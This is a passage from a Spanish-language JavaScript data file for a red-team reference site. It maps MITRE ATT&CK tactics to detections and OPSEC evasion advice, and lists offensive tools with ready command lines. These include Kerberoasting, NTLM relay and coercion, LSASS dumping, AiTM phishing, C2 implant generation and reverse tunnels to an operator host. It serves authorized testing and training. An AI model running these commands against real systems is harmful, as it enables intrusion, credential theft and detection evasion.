/* ==========================================================================
   RED TEAM FIELD MANUAL — Technical Reference Datasets
   MITRE ATT&CK, Tool Arsenal, Ports, Hashcat, Event IDs, OPSEC, Checklists
   Toda la guía orbita alrededor del principio OPSEC: cada técnica incluye su
   coste de telemetría y la consideración operativa para el operador.
   ========================================================================== */

window.RT_DATA = {
  /* ------------------------------------------------------------------------
     MITRE ATT&CK — 14 tácticas Enterprise. Cada una incluye:
       objective  : por qué la ejecuta un Red Team
       techniques : técnicas/sub-técnicas clave
       detection  : telemetría Blue Team que la delata
       opsec      : consideración OPSEC del operador (el eje de la guía)
     ------------------------------------------------------------------------ */
  mitreTactics: [
    {
      id: "TA0043",
      name: "Reconnaissance",
      es: "Reconocimiento",
      objective: "Recopilar información pasiva y activa sobre la organización objetivo (superficie externa, empleados, ASN, tecnologías y filtraciones) para planificar la operación.",
      techniques: [
        "T1595 Active Scanning (Vulnerability / Wordlist Scanning)",
        "T1592 Gather Victim Host Information",
        "T1589 Gather Victim Identity Information (Emails, Credenciales)",
        "T1590 Gather Victim Network Information (DNS, WHOIS, Certificados CT)",
        "T1593 Search Open Websites/Domains (OSINT, GitHub, Shodan)"
      ],
      detection: "Monitorización de registros de Certificate Transparency, alertas de escaneo perimetral en WAF/IDS, búsqueda de secretos expuestos en repositorios públicos y monitoreo de consultas DNS anómalas.",
      opsec: "Prioriza fuentes pasivas (CT, DNS pasivo, Shodan/Censys ya cacheado) sobre tráfico directo. Todo escaneo activo debe salir de IPs desechables, nunca de la infraestructura C2. El recon activo es la primera huella atribuible: sepáralo por completo."
    },
    {
      id: "TA0042",
      name: "Resource Development",
      es: "Desarrollo de Recursos",
      objective: "Establecer infraestructura aislada y resiliente (dominios categorizados, redirectors, servidores C2, cuentas y artefactos de prueba) antes del inicio operativo.",
      techniques: [
        "T1583 Acquire Infrastructure (Domains, VPS, CDN/Redirectors)",
        "T1584 Compromise Infrastructure",
        "T1585 Establish Accounts (Sock Puppets categorizados)",
        "T1587 Develop Capabilities (Payloads autorizados, herramientas custom)",
        "T1588 Obtain Capabilities (Tooling open-source, diccionarios, certificados)"
      ],
      detection: "Threat Intelligence externa sobre dominios recién registrados (NRDs) similares a la marca (typosquatting), análisis de certificados TLS emitidos y reputación de ASN.",
      opsec: "Envejece dominios (aged domains) y categorízalos antes de la operación. Cada función (phishing / C2 / exfil) usa infraestructura separada para que quemar una no comprometa las demás. Despliega con IaC efímera para destruir y rehacer sin dejar rastro reutilizable."
    },
    {
      id: "TA0001",
      name: "Initial Access",
      es: "Acceso Inicial",
      objective: "Validar la resiliencia del perímetro humano, lógico o físico para obtener un primer punto de apoyo controlado dentro del entorno objetivo.",
      techniques: [
        "T1566 Phishing (.001 Attachment / .002 Link / .003 Service)",
        "T1190 Exploit Public-Facing Application",
        "T1133 External Remote Services (VPN, Citrix, RDP, SSH)",
        "T1078 Valid Accounts (Password Spraying / Credential Stuffing)",
        "T1195 Supply Chain Compromise",
        "T1621 Multi-Factor Authentication Request Generation (MFA Fatigue)"
      ],
      detection: "Telemetría de pasarelas de correo (SPF/DKIM/DMARC), detección de autenticaciones anómalas (impossible travel, MFA fatigue), logs de WAF y alertas de EDR ante procesos hijos de navegadores/Office.",
      opsec: "El acceso inicial es irreversible en términos de ruido: un spray mal medido bloquea cuentas y delata la operación. Calcula el umbral de bloqueo (lockout) y aplica low-and-slow. El payload se detona en un solo host; valídalo antes contra un clon del EDR objetivo."
    },
    {
      id: "TA0002",
      name: "Execution",
      es: "Ejecución",
      objective: "Evaluar la capacidad de los controles de endpoint (EDR, AppLocker, WDAC, CLM) para bloquear o detectar la ejecución de código autorizado.",
      techniques: [
        "T1059 Command and Scripting Interpreter (.001 PowerShell, .003 cmd, .004 Bash)",
        "T1047 Windows Management Instrumentation",
        "T1106 Native API (ejecución in-process)",
        "T1053 Scheduled Task/Job",
        "T1204 User Execution"
      ],
      detection: "Sysmon Event ID 1 (Process Creation), PowerShell Script Block Logging (Event ID 4104), AMSI telemetry, políticas de Constrained Language Mode (CLM) y AppLocker/WDAC.",
      opsec: "Evita el patrón fork-and-run (procesos hijo cmd.exe/powershell.exe/rundll32.exe): es la relación padre-hijo más detectada (Sysmon ID 1). Prefiere ejecución en memoria (BOFs, in-process). Nunca lances PowerShell sin considerar Script Block Logging + AMSI."
    },
    {
      id: "TA0003",
      name: "Persistence",
      es: "Persistencia",
      objective: "Comprobar si un operador puede mantener acceso tras reinicios o rotaciones rutinarias sin disparar alertas de integridad del sistema.",
      techniques: [
        "T1547 Boot or Logon Autostart Execution (Registry Run Keys)",
        "T1543 Create or Modify System Process (Windows Service / Systemd)",
        "T1053 Scheduled Task/Job (Cron / Task Scheduler)",
        "T1546 Event Triggered Execution (WMI Subscriptions)",
        "T1098 Account Manipulation (SSH Keys, Entra ID App Roles, Shadow Credentials)"
      ],
      detection: "Sysmon Event ID 12/13/14 (Registry), Event ID 4698 (Scheduled Tasks), Event ID 7045 (New Service), Auditd en Linux sobre /etc/systemd y crontabs.",
      opsec: "La persistencia es el mayor riesgo de detección a largo plazo: cada mecanismo es un IoC durmiente. Documenta TODO lo que plantes para el cleanup. Prefiere persistencia de identidad (certificados AD CS, Shadow Credentials, claves de App) sobre artefactos en disco."
    },
    {
      id: "TA0004",
      name: "Privilege Escalation",
      es: "Escalada de Privilegios",
      objective: "Identificar configuraciones débiles de permisos, servicios, ACLs o identidades que permitan pasar de usuario estándar a privilegios administrativos o SYSTEM/root.",
      techniques: [
        "T1548 Abuse Elevation Control Mechanism (UAC, Sudo, SUID)",
        "T1068 Exploitation for Privilege Escalation",
        "T1134 Access Token Manipulation",
        "T1574 Hijack Execution Flow (DLL Search Order, LD_PRELOAD)",
        "T1649 Steal or Forge Authentication Certificates (AD CS)"
      ],
      detection: "Event ID 4672 (Special Privileges Assigned), monitoreo de cambios en grupos privilegiados (4728/4732), auditoría de plantillas AD CS y monitorización de binarios SUID/Capabilities.",
      opsec: "Prefiere rutas de escalada por configuración (ACLs, AD CS, delegación) frente a exploits de kernel/memoria, que son ruidosos e inestables y pueden tumbar el host (impacto no autorizado). La escalada por identidad no genera crash dumps ni alertas de EDR en memoria."
    },
    {
      id: "TA0005",
      name: "Defense Evasion",
      es: "Evasión de Defensas",
      objective: "Medir la profundidad real de la telemetría defensiva (más allá de firmas estáticas) evaluando comportamiento en memoria, logs y controles de red.",
      techniques: [
        "T1027 Obfuscated Files or Information",
        "T1055 Process Injection",
        "T1562 Impair Defenses (ETW/AMSI patching)",
        "T1218 System Binary Proxy Execution (LOLBins/LOLBAS)",
        "T1036 Masquerading"
      ],
      detection: "Sysmon Event ID 8 (CreateRemoteThread), Event ID 10 (ProcessAccess), ETW Threat Intelligence (ETW-Ti), análisis de pila de llamadas (call stack) y correlación SIEM de LOLBins.",
      opsec: "Deshabilitar defensas (T1562) es en sí mismo un IoC de alta fidelidad: apagar el EDR o parchear ETW/AMSI dispara alertas inmediatas. La mejor evasión es NO generar el evento, no suprimirlo. Mide el EDR; no lo apagues salvo que el escenario lo exija."
    },
    {
      id: "TA0006",
      name: "Credential Access",
      es: "Acceso a Credenciales",
      objective: "Evaluar la exposición de secretos en memoria, directorio activo, almacenes DPAPI, repositorios internos y tokens cloud.",
      techniques: [
        "T1003 OS Credential Dumping (.001 LSASS, .002 SAM, .003 NTDS.dit, .006 DCSync)",
        "T1558 Steal or Forge Kerberos Tickets (.003 Kerberoasting, .004 AS-REP, .001 Golden)",
        "T1555 Credentials from Password Stores (DPAPI, Keychain, Browsers)",
        "T1110 Brute Force / Password Spraying",
        "T1557 Adversary-in-the-Middle (LLMNR/NBT-NS, NTLM Relay)"
      ],
      detection: "Sysmon Event ID 10 sobre lsass.exe, Credential Guard / LSA Protection (RunAsPPL), Event ID 4769 (TGS RC4 0x17 anómalo), Event ID 4662 (DCSync) y bloqueo de LLMNR/mDNS.",
      opsec: "Tocar LSASS es de los actos más monitorizados (Sysmon ID 10, handle access): prefiere técnicas que no abran handle a lsass.exe (DPAPI remoto, DCSync, Kerberoast offline). El cracking es 100% offline y de ruido cero: externaliza ahí todo lo posible."
    },
    {
      id: "TA0007",
      name: "Discovery",
      es: "Descubrimiento",
      objective: "Mapear topología de red interna, relaciones de confianza en Active Directory, servicios internos, roles cloud y rutas hacia las Crown Jewels.",
      techniques: [
        "T1087 Account Discovery (Domain / Local / Cloud)",
        "T1482 Domain Trust Discovery",
        "T1046 Network Service Discovery",
        "T1069 Permission Groups Discovery (BloodHound / LDAP)",
        "T1526 Cloud Service Discovery"
      ],
      detection: "Detección de consultas LDAP masivas (Microsoft Defender for Identity / MDI), enumeración SAMR/NetSessionEnum, escaneos de puertos internos desde endpoints de usuario.",
      opsec: "El Discovery es donde más operadores se queman: un BloodHound con SharpHound -c All en un entorno con MDI genera una ráfaga LDAP anómala. Fracciona la recolección, usa métodos sigilosos (sin sesiones) y deja que las consultas Cypher trabajen offline sobre el grafo ya recolectado."
    },
    {
      id: "TA0008",
      name: "Lateral Movement",
      es: "Movimiento Lateral",
      objective: "Validar la segmentación de red, políticas de Tiering (Tier 0/1/2) y autenticación entre sistemas para alcanzar activos críticos.",
      techniques: [
        "T1021 Remote Services (.002 SMB, .006 WinRM, .001 RDP, SSH, WMI/DCOM)",
        "T1550 Use Alternate Authentication Material (PtH, PtT, Overpass-the-Hash)",
        "T1570 Lateral Tool Transfer",
        "T1563 Remote Service Session Hijacking"
      ],
      detection: "Event ID 4624 Tipo 3 (Network) y Tipo 10 (RemoteInteractive), Event ID 5140/5145 (Admin Shares), restricciones de Firewall entre estaciones de trabajo y segmentación de Tier 0.",
      opsec: "Respeta el modelo de Tiering: nunca expongas credenciales Tier 0 en un host Tier 1/2 (los recoge un dump posterior del defensor). Elige el canal según su huella: WMI/DCOM evita el servicio que crea PsExec (7045), pero deja 4624 Tipo 3. Mueve herramientas solo en memoria."
    },
    {
      id: "TA0009",
      name: "Collection",
      es: "Colección",
      objective: "Localizar y recopilar de forma controlada la evidencia que demuestra el acceso a los objetivos definidos en el alcance (Crown Jewels).",
      techniques: [
        "T1039 Data from Network Shared Drive (SYSVOL, File Shares)",
        "T1213 Data from Information Repositories (SharePoint, Confluence, Git)",
        "T1114 Email Collection",
        "T1560 Archive Collected Data",
        "T1005 Data from Local System"
      ],
      detection: "DLP (Data Loss Prevention), auditoría de acceso a ficheros sensibles (Event ID 4663), alertas de lectura masiva en repositorios internos o SharePoint.",
      opsec: "Recolecta solo la prueba mínima que demuestra el objetivo (una captura, un fichero canary), nunca el dato real productivo: exfiltrar PII/PCI real es un riesgo legal y de cumplimiento. La lectura masiva dispara DLP; sé quirúrgico y registra cada fichero tocado."
    },
    {
      id: "TA0011",
      name: "Command and Control",
      es: "Comando y Control (C2)",
      objective: "Verificar la capacidad de NDR, proxies TLS y firewalls de salida para detectar canales de comunicación persistentes, beaconing o túneles.",
      techniques: [
        "T1071 Application Layer Protocol (.001 Web HTTP/S, .004 DNS)",
        "T1572 Protocol Tunneling (SOCKS, TUN, SSH)",
        "T1090 Proxy (.002 External / Multi-hop Redirectors)",
        "T1102 Web Service (SaaS / Cloud APIs — Domain Fronting)",
        "T1573 Encrypted Channel"
      ],
      detection: "Análisis de beaconing (periodicidad y entropía en tráfico HTTP/DNS), inspección TLS/SSL, huellas JA3/JA4 anómalas y restricción de egress en servidores críticos.",
      opsec: "El beaconing regular es la firma más fácil de cazar: aplica Sleep alto + Jitter (≥30-40%) para romper la periodicidad. Alinea el perfil Malleable (URIs, User-Agent, headers) con el tráfico legítimo del entorno y cuida la huella JA3/JA4 del cliente TLS."
    },
    {
      id: "TA0010",
      name: "Exfiltration",
      es: "Exfiltración",
      objective: "Evaluar si los controles DLP y de egress permiten o detectan la salida controlada de datos de prueba (canary files) fuera del perímetro.",
      techniques: [
        "T1041 Exfiltration Over C2 Channel",
        "T1048 Exfiltration Over Alternative Protocol (DNS, ICMP, SFTP)",
        "T1567 Exfiltration Over Web Service (.002 Cloud Storage, Webhooks)",
        "T1030 Data Transfer Size Limits (Chunking / Throttling)"
      ],
      detection: "Umbrales anómalos de volumen saliente en proxy/firewall, inspección DNS de subdominios de alta entropía, políticas CASB y bloqueo de almacenamiento en la nube no autorizado.",
      opsec: "Prefiere canales que se mezclen con el negocio (servicios cloud ya aprobados: SharePoint, OneDrive, GitHub) sobre DNS/ICMP, hoy muy monitorizados. Fracciona (chunking) y limita la tasa (throttling) para no cruzar umbrales de volumen. Usa solo datos canary autorizados."
    },
    {
      id: "TA0040",
      name: "Impact",
      es: "Impacto",
      objective: "Demostrar (sin causar disrupción real ni destrucción en producción) el riesgo de negocio asociado a integridad, disponibilidad o fraude.",
      techniques: [
        "T1565 Data Manipulation (demostrado en entorno controlado)",
        "T1531 Account Access Removal",
        "T1486 Data Encrypted for Impact (simulación inocua con ficheros canary)",
        "T1496 Resource Hijacking"
      ],
      detection: "Monitorización de integridad de archivos (FIM), alertas tempranas en sistemas de backup/VSS y control estricto de cambios en sistemas transaccionales.",
      opsec: "El impacto NUNCA se ejecuta de verdad en producción: se demuestra la capacidad (acceso a la consola de backup, al VSS, a la transacción) sin pulsar el gatillo. Toda acción destructiva requiere aprobación explícita del White Team y un entorno controlado."
    }
  ],

  /* ------------------------------------------------------------------------
     ARSENAL DE HERRAMIENTAS
     ------------------------------------------------------------------------ */
  tools: [
    {
      name: "NetExec (nxc)",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Medio-Bajo",
      desc: "Sucesor moderno de CrackMapExec. Suite integral para enumeración y auditoría sobre SMB, LDAP, WinRM, WMI, MSSQL, RDP y SSH.",
      cmd: "nxc smb {{TARGET_IP}}/24 -u '{{USER}}' -p '{{PASS}}' --shares"
    },
    {
      name: "BloodHound CE / SharpHound",
      category: "Active Directory",
      platform: "Cross-Platform / C#",
      noise: "Medio-Alto",
      desc: "Mapeo basado en grafos de relaciones, ACLs, sesiones y rutas de ataque en Active Directory y Entra ID. OPSEC: fracciona métodos de recolección si hay MDI.",
      cmd: "bloodhound-python -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} -dc {{DC_IP}} -c All"
    },
    {
      name: "Certipy",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Bajo-Medio",
      desc: "Herramienta estándar para auditar y explotar AD CS (ESC1–ESC16): enrolamiento, PKINIT, Shadow Credentials, relay y Certifried (CVE-2022-26923).",
      cmd: "certipy find -u '{{USER}}@{{DOMAIN}}' -p '{{PASS}}' -dc-ip {{DC_IP}} -vulnerable -stdout"
    },
    {
      name: "Impacket Suite",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Variable",
      desc: "Colección de scripts Python para interactuar con protocolos Windows a bajo nivel (SMB, MSRPC, Kerberos, LDAP, TDS).",
      cmd: "impacket-GetUserSPNs {{DOMAIN}}/{{USER}}:'{{PASS}}' -dc-ip {{DC_IP}} -request"
    },
    {
      name: "bloodyAD",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Bajo",
      desc: "Manipulación de objetos AD vía LDAP/LDAPS sin tocar herramientas de MS: set de ACLs, Shadow Credentials, RBCD, contraseñas y UAC. Soporta autenticación Kerberos/cert.",
      cmd: "bloodyAD -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} --host {{DC_IP}} get writable"
    },
    {
      name: "Rubeus",
      category: "Active Directory",
      platform: "Windows / C#",
      noise: "Medio",
      desc: "Toolkit en C# para interacción directa con Kerberos en Windows: Kerberoasting selectivo, AS-REP, S4U, PKINIT, tgtdeleg y Diamond/Sapphire tickets.",
      cmd: "Rubeus.exe kerberoast /user:svc_sql /format:hashcat /nowrap"
    },
    {
      name: "Kerbrute",
      category: "Active Directory",
      platform: "Go / Cross-Platform",
      noise: "Bajo (sin 4625)",
      desc: "Enumeración rápida de usuarios y validación de credenciales mediante paquetes Kerberos Pre-Auth (AS-REQ) sin generar tráfico SMB ni Event ID 4625.",
      cmd: "kerbrute userenum -d {{DOMAIN}} --dc {{DC_IP}} users.txt"
    },
    {
      name: "Coercer",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Medio-Alto",
      desc: "Automatiza la coerción de autenticación (PetitPotam/MS-EFSR, PrinterBug/MS-RPRN, DFSCoerce/MS-DFSNM, ShadowCoerce) para forzar NTLM de cuentas de máquina.",
      cmd: "coercer coerce -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} -t {{DC_IP}} -l {{LHOST}}"
    },
    {
      name: "Certify / PKINITtools",
      category: "Active Directory",
      platform: "C# / Python",
      noise: "Bajo-Medio",
      desc: "Equivalentes Windows/Linux a Certipy para flujo de certificados: gettgtpkinit, getnthash (UnPAC-the-hash) y Pass-the-Cert.",
      cmd: "python3 gettgtpkinit.py -cert-pfx admin.pfx {{DOMAIN}}/administrator admin.ccache"
    },
    {
      name: "Whisker / pyWhisker",
      category: "Active Directory",
      platform: "C# / Python",
      noise: "Bajo",
      desc: "Abusa de msDS-KeyCredentialLink (Shadow Credentials) para añadir claves y autenticar vía PKINIT cuando se tiene GenericWrite/GenericAll sobre un objeto.",
      cmd: "pywhisker -d {{DOMAIN}} -u '{{USER}}' -p '{{PASS}}' --target 'victim$' --action add"
    },
    {
      name: "gMSADumper / GoldenGMSA",
      category: "Active Directory",
      platform: "Python / C#",
      noise: "Bajo",
      desc: "Lee contraseñas de cuentas gMSA (msDS-ManagedPassword) con permisos adecuados, o calcula la clave offline desde el KDS Root Key (Golden gMSA).",
      cmd: "python3 gMSADumper.py -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}}"
    },
    {
      name: "pyLAPS / LAPSDumper",
      category: "Active Directory",
      platform: "Python",
      noise: "Bajo",
      desc: "Lee contraseñas LAPS (ms-Mcs-AdmPwd / msLAPS-Password) de objetos de equipo sobre los que se tiene el derecho de lectura delegado.",
      cmd: "nxc ldap {{DC_IP}} -u '{{USER}}' -p '{{PASS}}' -M laps"
    },
    {
      name: "SharpSCCM / sccmhunter",
      category: "Active Directory",
      platform: "C# / Python",
      noise: "Medio",
      desc: "Auditoría de Microsoft Configuration Manager (SCCM/MECM): credenciales NAA, relay de cuentas de máquina del MP, CMPivot y takeover del site (ELEVATE).",
      cmd: "python3 sccmhunter.py find -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} -dc-ip {{DC_IP}}"
    },
    {
      name: "Evil-WinRM",
      category: "Lateral Movement",
      platform: "Linux / Ruby",
      noise: "Medio",
      desc: "Cliente interactivo de WinRM orientado a post-explotación con soporte para Pass-the-Hash, Kerberos, carga de scripts y transferencias.",
      cmd: "evil-winrm -i {{TARGET_IP}} -u '{{USER}}' -H '{{HASH}}'"
    },
    {
      name: "Responder",
      category: "Credential Access",
      platform: "Linux / Python",
      noise: "Alto",
      desc: "Auditoría de protocolos de resolución de nombres multicast/broadcast (LLMNR, NBT-NS, mDNS). Úsalo en modo análisis (-A) primero para no envenenar en producción sin aviso.",
      cmd: "sudo responder -I eth0 -wv"
    },
    {
      name: "mitm6",
      category: "Credential Access",
      platform: "Linux / Python",
      noise: "Alto",
      desc: "Evalúa la exposición de redes IPv4 que mantienen DHCPv6/SLAAC activo sin protección RA Guard o DNS dinámico seguro. Combínalo con ntlmrelayx.",
      cmd: "sudo mitm6 -d {{DOMAIN}}"
    },
    {
      name: "krbrelayx / ntlmrelayx",
      category: "Credential Access",
      platform: "Linux / Python",
      noise: "Medio",
      desc: "Núcleo del relay NTLM/Kerberos: relay a LDAP (RBCD/Shadow Creds), a AD CS (ESC8/ESC11), a SMB y unPAC. Combínalo con coerción para tomar cuentas de máquina.",
      cmd: "impacket-ntlmrelayx -t ldap://{{DC_IP}} --delegate-access --no-dump"
    },
    {
      name: "Ligolo-ng",
      category: "Pivoting & C2",
      platform: "Go / Cross-Platform",
      noise: "Bajo",
      desc: "Tunneling Capa 3 mediante interfaz TUN virtual. Permite enrutar paquetes nativos (nmap -sS, ping) sin proxychains.",
      cmd: "./agent -connect {{LHOST}}:11601 -ignore-cert"
    },
    {
      name: "Chisel",
      category: "Pivoting & C2",
      platform: "Go / Cross-Platform",
      noise: "Bajo-Medio",
      desc: "Túnel TCP/UDP sobre HTTP. Ideal para proxies SOCKS5 reversos y port forwarding en entornos restringidos.",
      cmd: "chisel server -p 8000 --reverse  # Cliente: chisel client {{LHOST}}:8000 R:socks"
    },
    {
      name: "Sliver C2",
      category: "Pivoting & C2",
      platform: "Go / Cross-Platform",
      noise: "Configurable",
      desc: "Framework C2 open-source multi-operador (Bishop Fox) con soporte mTLS, HTTP(S), DNS, WireGuard y gestor de extensiones Armory (BOFs).",
      cmd: "generate --mtls {{LHOST}} --os windows --arch amd64 --save ./implant.exe"
    },
    {
      name: "Havoc C2",
      category: "Pivoting & C2",
      platform: "C / C++ / Go",
      noise: "Configurable",
      desc: "Framework C2 moderno con agente Demon, soporte nativo para BOFs, indirect syscalls y sleep obfuscation (Ekko).",
      cmd: "teamserver server --profile profiles/havoc.yaotl"
    },
    {
      name: "Mythic C2",
      category: "Pivoting & C2",
      platform: "Docker / Polyglot",
      noise: "Configurable",
      desc: "Plataforma C2 modular en microservicios con agentes multiplataforma (Apollo, Poseidon, Medusa) y trazabilidad completa para reporting.",
      cmd: "sudo ./mythic-cli start"
    },
    {
      name: "Subfinder",
      category: "Recon & OSINT",
      platform: "Go / Cross-Platform",
      noise: "Pasivo",
      desc: "Enumeración pasiva de subdominios agregando fuentes OSINT y APIs (crt.sh, Shodan, Censys, VirusTotal, SecurityTrails).",
      cmd: "subfinder -d {{DOMAIN}} -all -recursive -o subs.txt"
    },
    {
      name: "Naabu",
      category: "Recon & OSINT",
      platform: "Go / Cross-Platform",
      noise: "Medio-Alto",
      desc: "Escáner rápido de puertos SYN/CONNECT escrito en Go, integrable en pipelines con Subfinder y Httpx.",
      cmd: "naabu -list subs.txt -top-ports 100 -o live_ports.txt"
    },
    {
      name: "Httpx",
      category: "Recon & OSINT",
      platform: "Go / Cross-Platform",
      noise: "Bajo-Medio",
      desc: "Sonda HTTP rápida que detecta servicios web activos, títulos, códigos de estado, tecnologías, TLS y CDN.",
      cmd: "cat subs.txt | httpx -title -tech-detect -status-code -o web_assets.txt"
    },
    {
      name: "Nuclei",
      category: "Web & AppSec",
      platform: "Go / Cross-Platform",
      noise: "Medio-Alto",
      desc: "Escáner basado en plantillas YAML para detectar CVEs, exposiciones, paneles por defecto y malas configuraciones con alta precisión.",
      cmd: "nuclei -l web_assets.txt -severity high,critical -o findings.txt"
    },
    {
      name: "FFUF",
      category: "Web & AppSec",
      platform: "Go / Cross-Platform",
      noise: "Alto",
      desc: "Fuzzer web de alto rendimiento para descubrimiento de rutas, parámetros, vhosts y endpoints de APIs.",
      cmd: "ffuf -u https://{{DOMAIN}}/FUZZ -w wordlist.txt -mc 200,301,302,403"
    },
    {
      name: "Nmap",
      category: "Recon & OSINT",
      platform: "Cross-Platform",
      noise: "Configurable",
      desc: "Estándar de descubrimiento de red, fingerprinting de servicios/SO y scripts NSE de auditoría.",
      cmd: "nmap -sS -sV -Pn -T3 --top-ports 1000 {{TARGET_IP}} -oA scan"
    },
    {
      name: "Gitleaks / TruffleHog",
      category: "Recon & OSINT",
      platform: "Go / Cross-Platform",
      noise: "Pasivo",
      desc: "Auditoría de historial Git, repositorios y sistemas de archivos para localizar claves API, tokens y credenciales hardcodeadas.",
      cmd: "trufflehog git https://github.com/org/repo --only-verified"
    },
    {
      name: "Evilginx2",
      category: "Initial Access",
      platform: "Go / Cross-Platform",
      noise: "Externo (Phishing)",
      desc: "Proxy inverso para phishing Adversary-in-the-Middle (AiTM): captura credenciales y cookies de sesión evadiendo MFA basado en apps/SMS. Solo con dominio y RoE aprobados.",
      cmd: "evilginx2 -p ./phishlets  # config + phishlet + lure"
    },
    {
      name: "GoPhish",
      category: "Initial Access",
      platform: "Go / Web",
      noise: "Externo (Phishing)",
      desc: "Framework de gestión de campañas de phishing autorizadas: plantillas, landing pages, seguimiento de aperturas/clics y reporting para la fase de Social Engineering.",
      cmd: "./gophish  # admin en https://127.0.0.1:3333"
    },
    {
      name: "GraphRunner / TokenTactics",
      category: "Cloud & Entra ID",
      platform: "PowerShell",
      noise: "Variable",
      desc: "Post-explotación en Microsoft 365 / Entra ID: abuso de tokens OAuth/refresh, device code phishing, pillage de correo, Teams y SharePoint, y persistencia por App.",
      cmd: "Invoke-RefreshToMSGraphToken -domain {{DOMAIN}} -refreshToken $rt"
    },
    {
      name: "LinPEAS / WinPEAS",
      category: "PrivEsc & Audit",
      platform: "Linux / Windows",
      noise: "Medio-Alto",
      desc: "Scripts exhaustivos de auditoría local para enumerar vectores de escalada, permisos débiles y secretos locales. Ruidosos en disco: valora PrivescCheck/Seatbelt para OPSEC fina.",
      cmd: "./linpeas.sh -a > /tmp/audit.txt"
    },
    {
      name: "Seatbelt / PrivescCheck",
      category: "PrivEsc & Audit",
      platform: "C# / PowerShell",
      noise: "Bajo-Medio",
      desc: "Enumeración de host Windows orientada a OPSEC (ejecutable en memoria): recopila información de seguridad, credenciales y rutas de privesc con menor huella que WinPEAS.",
      cmd: "Seatbelt.exe -group=all -q"
    },
    {
      name: "Snaffler",
      category: "Discovery",
      platform: "C# / Windows",
      noise: "Medio",
      desc: "Rastrea shares SMB del dominio buscando ficheros y secretos interesantes (contraseñas, claves, configs) con reglas de clasificación. Útil para localizar Crown Jewels.",
      cmd: "Snaffler.exe -s -o snaffler.log -d {{DOMAIN}}"
    },
    {
      name: "pspy64",
      category: "PrivEsc & Audit",
      platform: "Linux / Go",
      noise: "Bajo",
      desc: "Monitoriza procesos y eventos del sistema de archivos en tiempo real sin root (observa cron jobs ocultos y comandos con credenciales).",
      cmd: "./pspy64 -pf -i 1000"
    },
    {
      name: "ROADtools (roadrecon)",
      category: "Cloud & Entra ID",
      platform: "Python / Cross-Platform",
      noise: "Bajo",
      desc: "Framework de auditoría para Microsoft Entra ID (Azure AD). Extrae el grafo de identidades a SQLite y ofrece UI web de análisis.",
      cmd: "roadrecon auth && roadrecon gather && roadrecon ui"
    },
    {
      name: "AADInternals",
      category: "Cloud & Entra ID",
      platform: "PowerShell",
      noise: "Variable",
      desc: "Módulo PowerShell para reconocimiento, análisis de federación, tokens, PRT y configuraciones de Microsoft Entra ID / M365.",
      cmd: "Get-AADIntTenantDetails -DomainName '{{DOMAIN}}'"
    },
    {
      name: "Pacu",
      category: "Cloud & Entra ID",
      platform: "Python / AWS",
      noise: "Variable",
      desc: "Framework modular de auditoría ofensiva para AWS (IAM privesc, S3, Lambda, EC2, STS).",
      cmd: "python3 pacu.py  # Dentro: run iam__privesc_scan"
    },
    {
      name: "ScoutSuite / Prowler",
      category: "Cloud & Entra ID",
      platform: "Python / Multi-Cloud",
      noise: "Bajo (Read-Only)",
      desc: "Auditoría automatizada de postura de seguridad multi-cloud (AWS, Azure, GCP, M365) frente a benchmarks CIS.",
      cmd: "prowler aws --severity critical high"
    },
    {
      name: "Peirates / kube-hunter",
      category: "Cloud & Entra ID",
      platform: "Go / Python / K8s",
      noise: "Medio",
      desc: "Auditoría post-explotación en clústeres Kubernetes: ServiceAccounts, RBAC, acceso a metadatos cloud y escape de pods.",
      cmd: "./peirates -s https://kubernetes.default.svc:443"
    },
    {
      name: "Atomic Red Team",
      category: "Purple Team",
      platform: "Cross-Platform",
      noise: "Controlado",
      desc: "Biblioteca abierta de pruebas atómicas reproducibles mapeadas a técnicas MITRE ATT&CK para validar detecciones SIEM/EDR.",
      cmd: "Invoke-AtomicTest T1003.001 -CheckPrereqs"
    },
    {
      name: "MITRE Caldera",
      category: "Purple Team",
      platform: "Python / Web",
      noise: "Controlado",
      desc: "Plataforma de emulación autónoma de adversarios de MITRE basada en perfiles de grupos APT y ATT&CK.",
      cmd: "python3 server.py --insecure"
    },
    {
      name: "VECTR",
      category: "Purple Team",
      platform: "Docker / Web",
      noise: "N/A (Reporting)",
      desc: "Plataforma de registro y seguimiento de ejercicios Purple Team: correlaciona TTPs ejecutados con detecciones, cobertura ATT&CK y métricas MTTD/MTTC.",
      cmd: "docker compose up -d  # UI en https://localhost:8081"
    },
    {
      name: "Hashcat",
      category: "Credential Access",
      platform: "Cross-Platform / GPU",
      noise: "Offline (Cero)",
      desc: "Motor de auditoría de fortaleza de contraseñas offline acelerado por GPU. Ruido CERO sobre el objetivo: externaliza aquí todo el cracking.",
      cmd: "hashcat -m 13100 hashes.txt rockyou.txt -r rules/best64.rule"
    },
    {
      name: "DonPAPI",
      category: "Credential Access",
      platform: "Python / Linux",
      noise: "Medio",
      desc: "Auditoría remota de secretos DPAPI (navegadores, Credential Manager, Wi-Fi, claves maestras) sin abrir handle a LSASS.",
      cmd: "donpapi collect -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} -t {{TARGET_IP}}"
    },
    {
      name: "nanodump / SharpDPAPI",
      category: "Credential Access",
      platform: "BOF / C#",
      noise: "Bajo-Medio",
      desc: "Volcado de LSASS con menor huella (minidump en memoria, sin MiniDumpWriteDump clásico) y tratamiento offline de secretos DPAPI de dominio.",
      cmd: "nanodump --fork -w lsass.dmp   # BOF dentro del C2"
    }
  ],

  /* ------------------------------------------------------------------------
     PUERTOS CRÍTICOS
     ------------------------------------------------------------------------ */
  ports: [
    { port: "21 / TCP", service: "FTP", focus: "Acceso anónimo, versiones obsoletas, ficheros de configuración sensibles y transferencia en claro." },
    { port: "22 / TCP", service: "SSH", focus: "Métodos de auth (Password vs Key), túneles (-D/-L/-R), versiones OpenSSH, agent forwarding." },
    { port: "23 / TCP", service: "Telnet", focus: "Credenciales en claro, dispositivos de red/IoT legacy, banners con versión." },
    { port: "25 / 587", service: "SMTP", focus: "User enum (VRFY/EXPN/RCPT), Open Relay, validación de SPF/DKIM/DMARC para campañas autorizadas." },
